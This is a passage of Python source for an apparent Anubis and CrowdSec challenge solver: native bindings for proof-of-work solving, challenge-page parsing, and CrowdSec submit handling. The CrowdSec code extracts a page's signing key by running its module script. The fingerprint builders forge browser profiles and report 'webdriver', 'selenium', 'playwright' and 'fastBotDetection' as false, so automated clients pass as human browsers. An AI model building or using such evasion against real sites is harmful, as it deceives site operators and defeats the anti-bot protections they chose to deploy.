                *args, int(algorithm), int(kdf), *tail)
        elif self._has_altcha_alg:
            rc = self.lib.anubis_altcha_verify_alg(*args, int(algorithm), *tail)
        else:
            rc = self.lib.anubis_altcha_verify(*args, *tail)
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"Altcha verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK

    # -- MikuDOM: the fpscanner environment model -------------------------
    def mikudom_profiles(self) -> list[str]:
        if not self._has_mikudom:
            return []
        raw = self.lib.anubis_mikudom_profiles()
        return raw.decode().split(",") if raw else []

    def mikudom_fingerprint(self, profile: str = "chrome-win", url: str = "/",
                            nonce: str | None = None) -> str:
        """The fingerprint document fpscanner would emit for this profile."""
        if not self._has_mikudom:
            raise SolverError("this libanubis_solver.so has no MikuDOM support")
        buf = ctypes.create_string_buffer(32768)
        err = ctypes.create_string_buffer(512)
        rc = self.lib.anubis_mikudom_fingerprint(
            profile.encode(), url.encode(), (nonce or "").encode(),
            buf, len(buf), err, len(err),
        )
        if rc != ANUBIS_OK:
            detail = err.value.decode() or _RC_TEXT.get(rc, str(rc))
            raise SolverError(f"MikuDOM fingerprint failed: {detail}")
        return buf.value.decode()

    # -- CrowdSec AppSec challenge ---------------------------------------
    def crowdsec_js_available(self) -> bool:
        if not self._has_crowdsec:
            return False
        return bool(self.lib.anubis_crowdsec_js_available())

    def crowdsec_pow(self, salt: str, difficulty: int, threads: int = 0,
                     budget_ms: float = 0.0) -> tuple[str, str, float]:
        """sha256(salt||base36(nonce)) with `difficulty` leading zero bits."""
        if not self._has_crowdsec:
            raise SolverError("this libanubis_solver.so has no crowdsec support")
        nonce = ctypes.create_string_buffer(32)
        digest = ctypes.create_string_buffer(65)
        elapsed = ctypes.c_double(0.0)
        rc = self.lib.anubis_crowdsec_pow(
            salt.encode(), int(difficulty), int(threads), float(budget_ms),
            nonce, 32, digest, ctypes.byref(elapsed),
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"crowdsec pow failed: {_RC_TEXT.get(rc, rc)}")
        return nonce.value.decode(), digest.value.decode(), float(elapsed.value)

    def crowdsec_verify(self, salt: str, nonce: str, difficulty: int) -> bool:
        if not self._has_crowdsec:
            raise SolverError("this libanubis_solver.so has no crowdsec support")
        rc = self.lib.anubis_crowdsec_verify(
            salt.encode(), str(nonce).encode(), int(difficulty)
        )
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"crowdsec verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK

    def crowdsec_key(self, module_js: str, timeout_ms: float = 3000.0) -> tuple[str, int]:
        """Run the page's module in QuickJS and capture {key, epoch}."""
        if not self._has_crowdsec:
            raise SolverError("this libanubis_solver.so has no crowdsec support")
        key = ctypes.create_string_buffer(65)
        epoch = ctypes.c_int(0)
        err = ctypes.create_string_buffer(512)
        rc = self.lib.anubis_crowdsec_key(
            module_js.encode(), key, 65, ctypes.byref(epoch), float(timeout_ms),
            err, len(err),
        )
        if rc != ANUBIS_OK:
            detail = err.value.decode() or _RC_TEXT.get(rc, str(rc))
            raise SolverError(f"crowdsec key extraction failed: {detail}")
        return key.value.decode(), int(epoch.value)

    def crowdsec_submit(self, key_hex: str, r: str, ts: str, nonce: str,
                        fingerprint_json: str) -> tuple[str, str]:
        if not self._has_crowdsec:
            raise SolverError("this libanubis_solver.so has no crowdsec support")
        f = ctypes.create_string_buffer(len(fingerprint_json) * 2 + 64)
        sig = ctypes.create_string_buffer(65)
        rc = self.lib.anubis_crowdsec_submit(
            key_hex.encode(), r.encode(), ts.encode(), str(nonce).encode(),
            fingerprint_json.encode(), f, len(f), sig, 65,
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"crowdsec submit failed: {_RC_TEXT.get(rc, rc)}")
        return f.value.decode(), sig.value.decode()

    @property
    def version(self) -> str:
        return (self.lib.anubis_solver_version() or b"?").decode()

    def gpu_info(self) -> str | None:
        info = self.lib.anubis_gpu_info()
        return info.decode() if info else None

    def easter(self) -> str | None:
        """The `easter` export, or None when the loaded .so predates it."""
        if not self._has_easter:
            return None
        return (self.lib.easter() or b"").decode()

    def _backend_names(self, mask: int) -> list[str]:
        names = []
        for bit in BACKEND_BITS:
            if mask & bit:
                name = self.lib.anubis_backend_name(bit)
                names.append(name.decode() if name else f"0x{bit:02x}")
        return names

    def backends_compiled(self) -> list[str]:
        if not self._has_backends:
            return []
        return self._backend_names(int(self.lib.anubis_backends_compiled()))

    def backends_available(self) -> list[str]:
        if not self._has_backends:
            return []
        return self._backend_names(int(self.lib.anubis_backends_available()))

    def default_threads(self) -> int:
        return int(self.lib.anubis_default_threads())

    def affinity_info(self) -> str:
        return (self.lib.anubis_cpu_affinity_info() or b"").decode()

    def batch_width(self) -> int:
        return int(self.lib.anubis_batch_width())

    def set_gpu_verify(self, enable: bool) -> None:
        fn = getattr(self.lib, "anubis_set_gpu_verify", None)
        if fn is not None:
            fn.argtypes = [ctypes.c_int]
            fn.restype = None
            fn(1 if enable else 0)

    def gpu_verify(self) -> bool:
        fn = getattr(self.lib, "anubis_gpu_verify", None)
        if fn is None:
            return True
        fn.argtypes = []
        fn.restype = ctypes.c_int
        return bool(fn())

    def force_nvidia_boost_max(self) -> int:
        """Lock every NVIDIA GPU at its maximum SM clock (needs root).

        Returns 0 on success, or the negative code documented in the header:
        -1 no NVML, -2 no device, -3 needs root, -4 unsupported, -5 refused.
        """
        fn = getattr(self.lib, "anubis_nvidia_force_boost_max", None)
        if fn is None:
            return -1
        fn.argtypes = []
        fn.restype = ctypes.c_int
        return int(fn())

    def nvidia_clock_mhz(self) -> int:
        """Current SM clock of the first NVIDIA GPU, or -1."""
        fn = getattr(self.lib, "anubis_nvidia_clock_mhz", None)
        if fn is None:
            return -1
        fn.argtypes = []
        fn.restype = ctypes.c_int
        return int(fn())

    def nvidia_boost_info(self) -> str:
        fn = getattr(self.lib, "anubis_nvidia_boost_info", None)
        if fn is None:
            return "not available"
        fn.argtypes = []
        fn.restype = ctypes.c_char_p
        raw = fn()
        return raw.decode() if raw else "not available"

    def set_tpu_verify(self, enable: bool) -> None:
        fn = getattr(self.lib, "anubis_set_tpu_verify", None)
        if fn is not None:
            fn.argtypes = [ctypes.c_int]
            fn.restype = None
            fn(1 if enable else 0)

    def tpu_verify(self) -> bool:
        fn = getattr(self.lib, "anubis_tpu_verify", None)
        if fn is None:
            return True
        fn.argtypes = []
        fn.restype = ctypes.c_int
        return bool(fn())

    def tpu_available(self) -> bool:
        if not self._has_tpu:
            return False
        return bool(self.lib.anubis_tpu_available())

    def tpu_info(self) -> str | None:
        if not self._has_tpu:
            return None
        info = self.lib.anubis_tpu_info()
        return info.decode() if info else None

    def solve_tpu(
        self,
        challenge_hex: str,
        difficulty: int,
        max_nonce: int = 0,
        budget_ms: float = 0.0,
        use_le: bool | None = None,
    ) -> tuple[int, str, float] | None:
        """Raw `anubis_tpu_solve()`: returns None when no TPU is usable.

        Bypasses the core's dispatch, so ANUBIS_TPU_MIN_WORK and the CPU
        fallback do not apply, and anubis_tpu_verify() has no effect here (the
        backend always re-derives the winning digest on the host). Raises
        SolverError when the nonce range or the budget runs out.
        """
        if not self._has_tpu:
            return None
        raw = bytes.fromhex(challenge_hex)
        if not 1 <= len(raw) <= 51:
            raise ValueError("TPU challenges must be 1..51 bytes (one SHA-256 block)")
        if not 1 <= int(difficulty) <= 256:
            raise ValueError("difficulty must be 1..256")
        if use_le is None:
            use_le = raw[-1] >= 0x80
        out_nonce = ctypes.c_uint32(0)
        out_hex = ctypes.create_string_buffer(65)
        out_ms = ctypes.c_double(0.0)
        rc = self.lib.anubis_tpu_solve(
            raw,
            len(raw),
            int(difficulty),
            1 if use_le else 0,
            int(max_nonce),
            float(budget_ms),
            ctypes.byref(out_nonce),
            out_hex,
            ctypes.byref(out_ms),
        )
        if rc == ANUBIS_ERR_UNSOLVED:
            raise SolverError("TPU search exhausted its nonce range or budget")
        if rc != ANUBIS_OK:
            return None  # -1: no plugin, no device, compile or execute failed
        return out_nonce.value, out_hex.value.decode(), out_ms.value

    def sha256_hex(self, data: bytes) -> str:
        out = ctypes.create_string_buffer(65)
        rc = self.lib.anubis_sha256_hex(data, len(data), out)
        if rc != ANUBIS_OK:
            raise SolverError(f"sha256 failed: {_RC_TEXT.get(rc, rc)}")
        return out.value.decode()

    def solve_nibbles(
        self, challenge: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        out_nonce = ctypes.c_uint64(0)
        out_hex = ctypes.create_string_buffer(65)
        out_ms = ctypes.c_double(0.0)
        rc = self.lib.anubis_solve_nibbles(
            challenge.encode(),
            int(difficulty),
            int(threads),
            -1,
            float(budget_ms),
            ctypes.byref(out_nonce),
            out_hex,
            ctypes.byref(out_ms),
        )
        if rc != ANUBIS_OK:
            raise SolverError(
                f"nibble search failed: {_RC_TEXT.get(rc, f'code {rc}')}"
            )
        return out_nonce.value, out_hex.value.decode(), out_ms.value

    def verify_nibbles(self, challenge: str, nonce: int, difficulty: int) -> tuple[bool, str]:
        out = ctypes.create_string_buffer(65)
        rc = self.lib.anubis_verify_nibbles(
            challenge.encode(), int(nonce), int(difficulty), out
        )
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK, out.value.decode()

    def solve_bits(
        self, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        out_nonce = ctypes.c_uint32(0)
        out_hex = ctypes.create_string_buffer(65)
        out_ms = ctypes.c_double(0.0)
        rc = self.lib.anubis_solve_bits(
            challenge_hex.encode(),
            int(difficulty),
            int(threads),
            float(budget_ms),
            ctypes.byref(out_nonce),
            out_hex,
            ctypes.byref(out_ms),
        )
        if rc != ANUBIS_OK:
            raise SolverError(
                f"bit search failed: {_RC_TEXT.get(rc, f'code {rc}')}"
            )
        return out_nonce.value, out_hex.value.decode(), out_ms.value

    def _solve_wasm_alg(
        self, fn_name: str, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        fn = getattr(self.lib, fn_name)
        out_nonce = ctypes.c_uint32(0)
        out_hex = ctypes.create_string_buffer(65)
        out_ms = ctypes.c_double(0.0)
        rc = fn(
            challenge_hex.encode(),
            int(difficulty),
            int(threads),
            float(budget_ms),
            ctypes.byref(out_nonce),
            out_hex,
            ctypes.byref(out_ms),
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"{fn_name} failed: {_RC_TEXT.get(rc, f'code {rc}')}")
        return out_nonce.value, out_hex.value.decode(), out_ms.value

    def solve_argon2id(
        self, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        return self._solve_wasm_alg(
            "anubis_solve_argon2id", challenge_hex, difficulty, threads, budget_ms
        )

    def solve_hashx(
        self, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        return self._solve_wasm_alg(
            "anubis_solve_hashx", challenge_hex, difficulty, threads, budget_ms
        )

    def solve_meatrider(
        self, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        """SHA-256d over a Bitcoin header rebuilt from the challenge."""
        return self._solve_wasm_alg(
            "anubis_solve_meatrider", challenge_hex, difficulty, threads, budget_ms
        )

    # -- meatrider: the header and the price ladder ----------------------
    def active_kernel(self) -> str:
        """The kernel behind the last solve: avx512, avx2, cpu, cuda, hashx..."""
        fn = getattr(self.lib, "anubis_active_kernel", None)
        if fn is None:
            return "cpu"
        fn.restype = ctypes.c_char_p
        name = fn()
        return name.decode() if name else "cpu"

    # -- per-algorithm backend choice and benchmark ---------------------
    def set_preferred_backend(self, algorithm: str, backend: str) -> None:
        fn = getattr(self.lib, "anubis_set_preferred_backend", None)
        if fn is None:
            raise SolverError("this libanubis_solver has no backend preference API")
        fn.argtypes = [ctypes.c_char_p, ctypes.c_char_p]
        fn.restype = ctypes.c_int
        rc = fn(str(algorithm).encode(), str(backend or "auto").encode())
        if rc != ANUBIS_OK:
            raise SolverError(f"set_preferred_backend failed: {_RC_TEXT.get(rc, rc)}")

    def get_preferred_backend(self, algorithm: str) -> str:
        fn = getattr(self.lib, "anubis_get_preferred_backend", None)
        if fn is None:
            return "auto"
        fn.argtypes = [ctypes.c_char_p]
        fn.restype = ctypes.c_char_p
        raw = fn(str(algorithm).encode())
        return raw.decode() if raw else "auto"

    def benchmark_algorithm(self, algorithm: str, budget_ms: float = 4000.0) -> dict:
        fn = getattr(self.lib, "anubis_benchmark_algorithm", None)
        if fn is None:
            raise SolverError("this libanubis_solver has no benchmark API")
        fn.argtypes = [ctypes.c_char_p, ctypes.c_double, ctypes.c_char_p,
                       ctypes.c_size_t]
        fn.restype = ctypes.c_int
        buf = ctypes.create_string_buffer(65536)
        rc = fn(str(algorithm).encode(), float(budget_ms), buf, len(buf))
        if rc != ANUBIS_OK:
            raise SolverError(f"benchmark failed: {_RC_TEXT.get(rc, rc)}")
        return json.loads(buf.value.decode())

    def benchmark_all(self, budget_ms: float = 4000.0) -> dict:
        fn = getattr(self.lib, "anubis_benchmark_all", None)
        if fn is None:
            raise SolverError("this libanubis_solver has no benchmark API")
        fn.argtypes = [ctypes.c_double, ctypes.c_char_p, ctypes.c_size_t]
        fn.restype = ctypes.c_int
        buf = ctypes.create_string_buffer(65536)
        rc = fn(float(budget_ms), buf, len(buf))
        if rc != ANUBIS_OK:
            raise SolverError(f"benchmark failed: {_RC_TEXT.get(rc, rc)}")
        return json.loads(buf.value.decode())

    def autotune_all(self, budget_ms: float = 4000.0) -> dict:
        fn = getattr(self.lib, "anubis_autotune_all", None)
        if fn is None:
            raise SolverError("this libanubis_solver has no benchmark API")
        fn.argtypes = [ctypes.c_double, ctypes.c_char_p, ctypes.c_size_t]
        fn.restype = ctypes.c_int
        buf = ctypes.create_string_buffer(65536)
        rc = fn(float(budget_ms), buf, len(buf))
        if rc != ANUBIS_OK:
            raise SolverError(f"autotune failed: {_RC_TEXT.get(rc, rc)}")
        return json.loads(buf.value.decode())

    # -- GPU power ------------------------------------------------------
    def gpu_freq_mhz(self) -> int:
        """The Intel GPU clock right now, 0 when there is none."""
        fn = getattr(self.lib, "anubis_gpu_freq_mhz", None)
        if fn is None:
            return 0
        fn.restype = ctypes.c_int
        return int(fn())

    def gpu_boost(self, enable: bool = True) -> int:
        """Pin the GPU clock floor at the boost clock; -1 when not permitted."""
        fn = getattr(self.lib, "anubis_gpu_boost", None)
        if fn is None:
            return -1
        fn.argtypes = [ctypes.c_int]
        fn.restype = ctypes.c_int
        return int(fn(1 if enable else 0))

    def gpu_power_state(self) -> dict:
        """card, minute/max/boost MHz, writable, boost, ACPI profile."""
        fn = getattr(self.lib, "anubis_gpu_power_state", None)
        if fn is None:
            return {}
        fn.restype = ctypes.c_char_p
        raw = fn()
        if not raw:
            return {}
        try:
            return json.loads(raw.decode())
        except (ValueError, UnicodeDecodeError):
            return {}

    def meatrider_header(self, challenge_hex: str, difficulty: int, nonce: int) -> str:
        """The 80-byte block header, as 160 hex characters."""
        out = ctypes.create_string_buffer(161)
        rc = self.lib.anubis_meatrider_header(
            challenge_hex.encode(), int(difficulty), int(nonce), out
        )
        if rc != ANUBIS_OK:
            raise SolverError(f"meatrider_header failed: {_RC_TEXT.get(rc, rc)}")
        return out.value.decode()

    def meatrider_bits(self, difficulty: int) -> int:
        return int(self.lib.anubis_meatrider_bits(int(difficulty)))

    def meatrider_price_usd(self, difficulty: int, usd_per_th_day: float = 0.0) -> float:
        return float(self.lib.anubis_meatrider_price_usd(int(difficulty),
                                                         float(usd_per_th_day)))

    def meatrider_asic_seconds(self, difficulty: int, hashrate: float = 0.0) -> float:
        return float(self.lib.anubis_meatrider_asic_seconds(int(difficulty),
                                                            float(hashrate)))

    def meatrider_tier(self, difficulty: int) -> str | None:
        name = self.lib.anubis_meatrider_tier(int(difficulty))
        return name.decode() if name else None

    def meatrider_difficulty_for_usd(self, usd: float,
                                     usd_per_th_day: float = 0.0) -> int:
        return int(self.lib.anubis_meatrider_difficulty_for_usd(float(usd),
                                                                float(usd_per_th_day)))

    def _verify_wasm_alg(
        self, fn_name: str, challenge_hex: str, nonce: int, difficulty: int
    ) -> tuple[bool, str]:
        fn = getattr(self.lib, fn_name)
        out = ctypes.create_string_buffer(65)
        rc = fn(challenge_hex.encode(), int(nonce), int(difficulty), out)
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK, out.value.decode()

    def verify_argon2id(self, challenge_hex: str, nonce: int, difficulty: int) -> tuple[bool, str]:
        return self._verify_wasm_alg(
            "anubis_verify_argon2id", challenge_hex, nonce, difficulty
        )

    def verify_hashx(self, challenge_hex: str, nonce: int, difficulty: int) -> tuple[bool, str]:
        return self._verify_wasm_alg(
            "anubis_verify_hashx", challenge_hex, nonce, difficulty
        )

    def verify_meatrider(
        self, challenge_hex: str, nonce: int, difficulty: int
    ) -> tuple[bool, str]:
        return self._verify_wasm_alg(
            "anubis_verify_meatrider", challenge_hex, nonce, difficulty
        )

    def solve_tensor(
        self, challenge_hex: str, difficulty: int, threads: int, budget_ms: float
    ) -> tuple[int, str, float]:
        """The `tensor` proof is deterministic: one GEMM and its digest.

        There is nothing to search, so threads and budget_ms do not apply; the
        nonce is always 0. Kept in the same shape as the other solvers so the
        caller does not need a second code path.
        """
        if hasattr(self.lib, "anubis_solve_tensor"):
            nonce = ctypes.c_uint32(0)
            out = ctypes.create_string_buffer(65)
            elapsed_c = ctypes.c_double(0.0)
            rc = self.lib.anubis_solve_tensor(
                challenge_hex.encode(), int(difficulty), int(threads),
                float(budget_ms), ctypes.byref(nonce), out, ctypes.byref(elapsed_c)
            )
            if rc != ANUBIS_OK:
                raise SolverError(f"tensor solve failed: {_RC_TEXT.get(rc, rc)}")
            return int(nonce.value), out.value.decode(), float(elapsed_c.value)

        fn = self.lib.anubis_tensor_digest
        fn.restype = ctypes.c_int
        fn.argtypes = [ctypes.c_char_p, ctypes.c_int, ctypes.c_char_p]
        out = ctypes.create_string_buffer(65)
        started = time.perf_counter()
        rc = fn(challenge_hex.encode(), int(difficulty), out)
        elapsed = (time.perf_counter() - started) * 1000.0
        if rc != ANUBIS_OK:
            raise SolverError(f"tensor digest failed: {_RC_TEXT.get(rc, rc)}")
        return 0, out.value.decode(), elapsed

    def verify_tensor(self, challenge_hex: str, nonce: int, difficulty: int) -> tuple[bool, str]:
        return self._verify_wasm_alg(
            "anubis_verify_tensor", challenge_hex, nonce, difficulty
        )

    def tensor_v_root(self, challenge_hex: str, difficulty: int) -> tuple[str, float]:
        """The `tensor-v` commitment: one GEMM and a Merkle root (hex)."""
        fn = getattr(self.lib, "anubis_tensor_v_root", None)
        if fn is None:
            raise SolverError("this libanubis_solver.so has no tensor-v support")
        fn.argtypes = [ctypes.c_char_p, ctypes.c_int, ctypes.c_char_p]
        fn.restype = ctypes.c_int
        out = ctypes.create_string_buffer(65)
        started = time.perf_counter()
        rc = fn(challenge_hex.encode(), int(difficulty), out)
        elapsed = (time.perf_counter() - started) * 1000.0
        if rc != ANUBIS_OK:
            raise SolverError(f"tensor-v root failed: {_RC_TEXT.get(rc, rc)}")
        return out.value.decode(), elapsed

    def tensor_v_witness(
        self, challenge_hex: str, difficulty: int, blocks: list[int],
        positions: list[int]
    ) -> str:
        """The sampled blocks and their Merkle proofs, as the server's hex blob."""
        fn = getattr(self.lib, "anubis_tensor_v_witness", None)
        if fn is None:
            raise SolverError("this libanubis_solver.so has no tensor-v support")
        n = len(blocks)
        b = (ctypes.c_uint32 * n)(*[int(x) for x in blocks])
        p = (ctypes.c_uint32 * n)(*[int(x) for x in positions])
        cap = 1 << 22
        out = ctypes.create_string_buffer(cap)
        fn.argtypes = [
            ctypes.c_char_p, ctypes.c_int, ctypes.POINTER(ctypes.c_uint32),
            ctypes.POINTER(ctypes.c_uint32), ctypes.c_int, ctypes.c_char_p,
            ctypes.c_size_t,
        ]
        fn.restype = ctypes.c_int
        rc = fn(challenge_hex.encode(), int(difficulty), b, p, n, out, cap)
        if rc != ANUBIS_OK:
            raise SolverError(f"tensor-v witness failed: {_RC_TEXT.get(rc, rc)}")
        return out.value.decode()

    def verify_bits(self, challenge_hex: str, nonce: int, difficulty: int) -> tuple[bool, str]:
        out = ctypes.create_string_buffer(65)
        rc = self.lib.anubis_verify_bits(
            challenge_hex.encode(), int(nonce), int(difficulty), out
        )
        if rc not in (ANUBIS_OK, ANUBIS_ERR_UNSOLVED):
            raise SolverError(f"verify failed: {_RC_TEXT.get(rc, rc)}")
        return rc == ANUBIS_OK, out.value.decode()


# ---------------------------------------------------------------------------
# Challenge parsing
# ---------------------------------------------------------------------------

_JSON_SCRIPT_RE = re.compile(
    r'<script[^>]*\bid="anubis_challenge"[^>]*>(.*?)</script>', re.S | re.I
)
_ANY_JSON_SCRIPT_RE = re.compile(
    r'<script[^>]*type="application/json"[^>]*>(.*?)</script>', re.S | re.I
)
_SCRIPT_CLOSE_RE = re.compile(r"</script", re.I)


def _script_body_around(html: str, marker_lower: int) -> str | None:
    """Return the body of the <script> element containing a marker at index.

    String search first and regex only as a shape fallback: on a normal page
    this avoids running two case-insensitive DOTALL regexes over the body.
    """
    open_at = html.rfind("<script", 0, marker_lower)
    if open_at == -1:
        close_match = re.search(
            r"<script[^>]*>", html[:marker_lower], re.I | re.S
        )
        if close_match is None:
            return None
        open_at = close_match.start()
    gt = html.find(">", open_at)
    if gt == -1:
        return None
    close_match = _SCRIPT_CLOSE_RE.search(html, gt + 1)
    if close_match is None:
        return None
    return html[gt + 1:close_match.start()]


def parse_challenge(html: str) -> AnubisChallenge | None:
    """Extract the embedded challenge JSON from an Anubis challenge page.

    Returns ``None`` when the page is not a challenge page (i.e. the request
    already passed, or the target is not protected).
    """
    body: str | None = None
    marker = html.find('id="anubis_challenge"')
    if marker == -1:
        m = re.search(r'id\s*=\s*["\']anubis_challenge["\']', html, re.I)
        if m is not None:
            marker = m.start()
    if marker != -1:
        body = _script_body_around(html, marker)
    if body is None:
        # Defensive fallback: find any JSON script tag that looks like a
        # challenge payload. Keeps working if templ changes the tag shape.
        for candidate in _ANY_JSON_SCRIPT_RE.finditer(html):
            candidate_body = candidate.group(1)
            if '"randomData"' in candidate_body and '"rules"' in candidate_body:
                body = candidate_body
                break
    if body is None:
        return None

    body = body.strip()
    try:
        payload = json.loads(body)
    except json.JSONDecodeError as exc:
        raise ChallengeError(f"challenge JSON is not valid JSON: {exc}") from exc
    return AnubisChallenge.from_payload(payload)


# ---------------------------------------------------------------------------
# CrowdSec AppSec challenge mode
# ---------------------------------------------------------------------------

CROWDSEC_SUBMIT_PATH = "/crowdsec-internal/challenge/submit"

# MikuDOM modelled browsers. The names match anubis_mikudom_profiles().
MIKUDOM_DEFAULT_PROFILE = "chrome-win"
MIKUDOM_PROFILES = ("chrome-win", "chrome-linux", "firefox-linux", "safari-mac")
CROWDSEC_DIFFICULTY = {
    "disabled": 0,
    "low": 18,
    "medium": 20,
    "high": 22,
    "impossible": 256,
}

_CROWDSEC_PARAMS_RE = re.compile(
    r'<script[^>]*>\s*var\s+_powD=(\d+)\s*,\s*_powP="([^"]*)"\s*,'
    r'\s*_powM="([^"]*)"\s*,\s*_ts="([^"]*)"\s*,\s*_r="([^"]*)"',
    re.S | re.I,
)
_CROWDSEC_MODULE_RE = re.compile(
    r'<script[^>]*type="module"[^>]*>(.*?)</script>', re.S | re.I
)


@dataclass
class CrowdSecChallenge:
    """One CrowdSec AppSec challenge, as served in the page."""

    difficulty: int
    salt: str              # _powP, the PoW prefix
    salt_mac: str          # _powM, HMAC over salt/r/ts/difficulty
    timestamp: str         # _ts, UnixNano as text
    seed: str              # _r, per-challenge nonce
    module_js: str         # the <script type="module"> body (K lives here)
    submit_path: str = CROWDSEC_SUBMIT_PATH

    @classmethod
    def from_html(cls, html: str,
                  submit_path: str = CROWDSEC_SUBMIT_PATH) -> CrowdSecChallenge | None:
        """Parse a challenge page; None when it is not one."""
        match = _CROWDSEC_PARAMS_RE.search(html)
        if match is None:
            return None
        modules = _CROWDSEC_MODULE_RE.findall(html)
        if not modules:
            raise ChallengeError("crowdsec challenge page has no module script")
        # The per-epoch module is the one that carries the reserved hook name;
        # the static bundle has it too, so prefer the last occurrence when both
        # are present as one script (they are concatenated server-side).
        module = modules[-1]
        return cls(
            difficulty=int(match.group(1)),
            salt=match.group(2),
            salt_mac=match.group(3),
            timestamp=match.group(4),
            seed=match.group(5),
            module_js=module,
            submit_path=submit_path,
        )

    def solve(
        self,
        solver: AnubisSolver,
        *,
        fingerprint: str | None = None,
        threads: int | None = None,
        profile: str | None = None,
        url: str = "/",
    ) -> CrowdSecSolution:
        """Recover K_epoch, do the PoW, and build the submit form fields.

        With no explicit ``fingerprint``, MikuDOM builds one for ``profile``
        (an fpscanner-equivalent document, including the real fsid). Older
        .so builds fall back to the minimal template.
        """
        started = time.perf_counter()
        if fingerprint is None:
            if getattr(solver, "mikudom", False):
                fingerprint = solver.mikudom_fingerprint(
                    profile or MIKUDOM_DEFAULT_PROFILE, url
                )
            else:
                fingerprint = crowdsec_fingerprint(url)
        key_hex, epoch = solver.crowdsec_key(self.module_js)
        nonce, digest, _ = solver.crowdsec_pow(
            self.salt, self.difficulty, threads if threads is not None else 0
        )
        f, sig = solver.crowdsec_submit(
            key_hex, self.seed, self.timestamp, nonce, fingerprint
        )
        payload = {
            "f": f,
            "r": self.seed,
            "ts": self.timestamp,
            "sig": sig,
            "n": nonce,
            "p": self.salt,
            "m": self.salt_mac,
            "d": str(self.difficulty),
            "u": urlsplit(url).path or "/",
        }
        return CrowdSecSolution(
            challenge=self,
            key_hex=key_hex,
            epoch=epoch,
            nonce=nonce,
            digest=digest,
            fingerprint=fingerprint,
            payload=payload,
            elapsed_ms=(time.perf_counter() - started) * 1000.0,
        )


@dataclass
class CrowdSecSolution:
    challenge: CrowdSecChallenge
    key_hex: str
    epoch: int
    nonce: str
    digest: str
    fingerprint: str
    payload: dict[str, str]
    elapsed_ms: float


def parse_crowdsec_challenge(html: str) -> CrowdSecChallenge | None:
    """Extract the CrowdSec challenge from an AppSec challenge page."""
    return CrowdSecChallenge.from_html(html)


def crowdsec_fingerprint(url: str = "/") -> str:
    """A minimal, internally consistent fingerprint.

    The server only JSON-unmarshals this; it is not proof of anything. The
    defaults describe an ordinary non-automated browser so rules that look at
    `fastBotDetection` see a clean value.
    """
    return json.dumps(
        {
            "signals": {
                "automation": {
                    "webdriver": False,
                    "webdriverWritable": False,
                    "selenium": False,
                    "cdp": False,
                    "playwright": False,
                },
                "device": {"cpuCount": 8, "memory": 8, "platform": "Linux x86_64"},
                "browser": {"userAgent": "", "features": {"bitmask": "0"}},
                "locale": {"language": "en-US", "timezone": "UTC"},
                "contexts": {},
            },
            "fsid": "anubis-crowdsec-solver",
            "nonce": "",
            "time": int(time.time() * 1000),
            "url": url,
            "fastBotDetection": False,
            "fastBotDetectionDetails": {},
        },
        separators=(",", ":"),
    )


def mikudom_fingerprint(profile: str = MIKUDOM_DEFAULT_PROFILE,
                        url: str = "/", nonce: str | None = None,
                        lib_path: str | os.PathLike | None = None) -> str:
    """The fingerprint fpscanner would emit for one modelled browser.

    This does not execute the scanner: MikuDOM evaluates its output function
    over a fixed environment in C, so the document (including fsid) is what a
    real browser with that profile would produce. No .so probe is needed.
    """
    return _Native(lib_path).mikudom_fingerprint(profile, url, nonce)


# ---------------------------------------------------------------------------
# Solver
# ---------------------------------------------------------------------------


class AnubisSolver:
    """Solve anubis challenges using the native C engine."""

    ALGORITHMS = frozenset(
        {"fast", "slow", "sha256", "wasm-sha256", "argon2id", "hashx", "tensor",
         "tensor-v", "meatrider", "metarefresh", "preact"}
    )

    def __init__(
        self,
        lib_path: str | os.PathLike | None = None,
        threads: int | None = None,
        budget_ms: float = 0.0,
        verify_gpu: bool = True,
        verify_tpu: bool | None = None,
    ) -> None:
        self._native = _Native(lib_path)
        if threads is None:
            threads = self._native.default_threads()
        self.threads = max(1, min(256, int(threads)))
        self.budget_ms = float(budget_ms)
        self._native.set_gpu_verify(verify_gpu)
        # None leaves the TPU decision to ANUBIS_TPU_NO_VERIFY / the libtpu
        # default (on), so the environment variable is not silently overridden.
        if verify_tpu is not None:
            self._native.set_tpu_verify(verify_tpu)
        self._applied_backends: dict[str, str] = {}
        self.reload_backends()

    # -- per-algorithm backends -----------------------------------------
    _BACKEND_ALGORITHMS = ("fast", "sha256", "argon2id", "hashx", "meatrider")

    @staticmethod
    def _canonical_algorithm(algorithm: str) -> str:
        name = str(algorithm).lower()
        if name == "slow":
            return "fast"
        if name in ("wasm-sha256", "sha256"):
            return "sha256"
        return name

    def _backend_config_path(self) -> Path:
        base = os.environ.get("XDG_CONFIG_HOME") or str(Path.home() / ".config")
        return Path(base) / "anubis-solver" / "backends.json"

    def reload_backends(self) -> dict[str, str]:
        """Re-read the saved per-algorithm choices and apply them."""
        path = self._backend_config_path()
        try:
            data = json.loads(path.read_text())
            if not isinstance(data, dict):
                data = {}
        except (OSError, ValueError):
            data = {}
        choices: dict[str, str] = {}
        for alg in self._BACKEND_ALGORITHMS:
            backend = data.get(alg)
            if backend:
                choices[alg] = str(backend)
        for alg in set(self._applied_backends) | set(choices):
            backend = choices.get(alg, "auto")
            try:
                self._native.set_preferred_backend(alg, backend)
            except SolverError:
                pass
        self._applied_backends = choices
        return dict(choices)

    def _save_backends(self) -> None:
        path = self._backend_config_path()
        try:
